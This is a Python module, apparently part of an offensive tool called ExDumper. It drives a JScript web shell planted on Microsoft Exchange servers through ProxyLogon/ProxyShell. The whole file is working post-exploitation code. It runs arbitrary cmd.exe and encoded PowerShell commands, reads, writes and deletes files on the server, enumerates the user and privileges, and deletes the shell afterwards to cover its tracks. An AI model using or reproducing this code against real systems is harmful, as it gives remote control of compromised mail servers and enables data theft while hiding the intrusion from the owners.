"""Interaction with a deployed ASPX/JScript web shell."""

from __future__ import annotations

import base64
import json
from dataclasses import dataclass

from .core import UI, ExDumperError, get_ui
from .http import ExchangeSession, HttpResponse
from .utils import b64e


@dataclass
class ShellResult:
    output: str
    status: int = 200
    error: str = ""

    @property
    def ok(self) -> bool:
        return self.status == 200 and not self.error


class WebShell:
    """Client for the minimal ``eval(Request["data"])`` JScript shell.

    Every operation sends a self-contained JScript snippet, so the file
    dropped on the server stays tiny (important for ProxyLogon/ProxyShell,
    where the payload travels through a virtual-directory property).
    """

    def __init__(self, session: ExchangeSession, url: str, *, param: str = "data", ui: UI | None = None) -> None:
        self.session = session
        self.url = url
        self.param = param
        self.ui = ui or get_ui()

    # -- transport -------------------------------------------------------
    def _eval(self, script: str, timeout: float | None = None) -> HttpResponse:
        return self.session.post(
            self.url,
            data={self.param: script},
            headers={
                "Content-Type": "application/x-www-form-urlencoded",
                "User-Agent": self.session.target.user_agent,
            },
            timeout=timeout,
        )

    @staticmethod
    def _js(value: str) -> str:
        """JSON-encode a Python string into a valid JScript string literal."""
        return json.dumps(value)

    # -- operations ------------------------------------------------------
    def alive(self) -> bool:
        response = self._eval('Response.Write("PONG");', timeout=20)
        return response.status == 200 and "PONG" in response.text

    def exec(self, command: str, timeout: float | None = None) -> ShellResult:
        script = (
            "var __o='';try{var __p=new ActiveXObject('WScript.Shell').Exec("
            f"'cmd.exe /c ' + {self._js(command)});"
            "__o=__p.StdOut.ReadAll()+__p.StdErr.ReadAll();"
            "}catch(e){__o='ERROR: '+e.message;}Response.Write(__o);"
        )
        response = self._eval(script, timeout=timeout)
        text = response.text
        if response.status != 200:
            return ShellResult("", response.status, f"HTTP {response.status}: {text[:200]}")
        if text.startswith("ERROR: "):
            return ShellResult("", response.status, text[7:])
        return ShellResult(text, response.status)

    def powershell(self, script: str, timeout: float | None = None) -> ShellResult:
        encoded = base64.b64encode(script.encode("utf-16-le")).decode()
        return self.exec(f"powershell -NoProfile -NonInteractive -EncodedCommand {encoded}", timeout=timeout)

    def read_file(self, path: str, timeout: float | None = None) -> ShellResult:
        script = (
            "try{var __s=new ActiveXObject('ADODB.Stream');__s.Type=1;__s.Open();"
            f"__s.LoadFromFile({self._js(path)});Response.BinaryWrite(__s.Read());"
            "}catch(e){Response.Write('ERROR: '+e.message);}"
        )
        response = self._eval(script, timeout=timeout)
        if response.status == 200 and response.content.startswith(b"ERROR: "):
            return ShellResult("", 200, response.content[7:].decode("utf-8", errors="replace"))
        if response.status != 200:
            return ShellResult("", response.status, f"HTTP {response.status}")
        return ShellResult(response.content.decode("latin-1"), response.status)

    def read_bytes(self, path: str, timeout: float | None = None) -> bytes:
        result = self.read_file(path, timeout)
        if result.error:
            raise ExDumperError(f"shell read failed for {path}: {result.error}")
        return result.output.encode("latin-1")

    def write_file(self, path: str, data: bytes, timeout: float | None = None) -> ShellResult:
        encoded = b64e(data)
        script = (
            "try{var __d=new ActiveXObject('MSXML2.DOMDocument');var __n=__d.createElement('b');"
            f"__n.dataType='bin.base64';__n.text={self._js(encoded)};"
            "var __s=new ActiveXObject('ADODB.Stream');__s.Type=1;__s.Open();"
            f"__s.Write(__n.nodeTypedValue);__s.SaveToFile({self._js(path)},2);Response.Write('OK');"
            "}catch(e){Response.Write('ERROR: '+e.message);}"
        )
        response = self._eval(script, timeout=timeout)
        text = response.text
        if text.strip() == "OK":
            return ShellResult("OK", response.status)
        if text.startswith("ERROR: "):
            return ShellResult("", response.status, text[7:])
        return ShellResult(text, response.status, "unexpected shell response")

    def delete_file(self, path: str, timeout: float | None = None) -> ShellResult:
        script = (
            "try{new ActiveXObject('Scripting.FileSystemObject').DeleteFile("
            f"{self._js(path)},true);Response.Write('OK');"
            "}catch(e){Response.Write('ERROR: '+e.message);}"
        )
        response = self._eval(script, timeout=timeout)
        text = response.text
        if text.strip() == "OK":
            return ShellResult("OK", response.status)
        return ShellResult("", response.status, text)

    def info(self, timeout: float | None = None) -> dict[str, str]:
        commands = {
            "user": "whoami",
            "groups": "whoami /groups",
            "host": "hostname",
            "os": "ver",
            "path": "echo %PATH%",
            "cwd": "cd",
        }
        info: dict[str, str] = {}
        for key, command in commands.items():
            result = self.exec(command, timeout=timeout)
            info[key] = result.output.strip() if result.ok else f"<failed: {result.error}>"
        return info

    def remove(self) -> ShellResult:
        """Delete the shell from disk using the mapped physical path."""
        script = (
            "try{var __p=Server.MapPath(Request.Path);"
            "new ActiveXObject('Scripting.FileSystemObject').DeleteFile(__p,true);"
            "Response.Write('OK');}catch(e){Response.Write('ERROR: '+e.message);}"
        )
        response = self._eval(script, timeout=30)
        text = response.text
        if text.strip() == "OK":
            return ShellResult("OK", response.status)
        return ShellResult("", response.status, text)
